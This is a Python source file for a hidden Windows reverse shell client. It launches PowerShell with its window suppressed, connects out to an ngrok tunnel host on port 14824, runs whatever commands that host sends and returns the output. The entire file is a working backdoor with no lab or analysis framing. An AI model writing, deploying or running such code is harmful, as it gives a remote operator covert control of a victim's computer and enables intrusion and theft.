import socket
import subprocess
from typing import Tuple

MAX_BYTES = 1234567

class PowerShellSession:
    def __init__(self):
        
        # On Windows, use this flag to hide the window
        CREATE_NO_WINDOW = 0x08000000

        self.proc = subprocess.Popen(
            ["powershell.exe", "-NoExit", "-Command", "-"],
            encoding='cp437',
            stdin=subprocess.PIPE,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
            creationflags=CREATE_NO_WINDOW  # This hides the terminal window
        )

    def send(self, command: str) -> str:
        """Send a command to the PowerShell session and return output."""
        if not self.proc or not self.proc.stdin or not self.proc.stdout or not self.proc.stderr:
            return ""

        # Marker to detect end of command output
        end_marker = "---END---"
        self.proc.stdin.write(f"{command}; echo '{end_marker}'\n")
        self.proc.stdin.flush()

        output_lines = []
        while True:
            line = self.proc.stdout.readline()
            if not line:
                break

            line = line.strip()
            if end_marker in line:
                break

            output_lines.append(line)

        return "\n".join(output_lines)


class Client:
    def __init__(self):
        self.sock = None
        self.ps = PowerShellSession()

    def get_server_info(self) -> Tuple[str, int]:
        """Return server address and port."""
        return ("0.tcp.eu.ngrok.io", 14824)

    def connect(self):
        """Connect to the server."""
        address = self.get_server_info()
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.sock.connect(address)
    
    def get_socket(self):
        return self.sock
    
    def run_command(self, command) -> str:
        """Run a general command"""
        return self.ps.send(command)

def main():
    client = Client()
    client.connect()

    # Give current directory
    soc = client.get_socket()

    while True:
        command = soc.recv(MAX_BYTES).decode()
        if command == "exit":
            break

        res = client.run_command(command)
        soc.sendall(res.encode())

    #---END---#
    soc.close()
    exit()

if __name__ == "__main__":
    main()

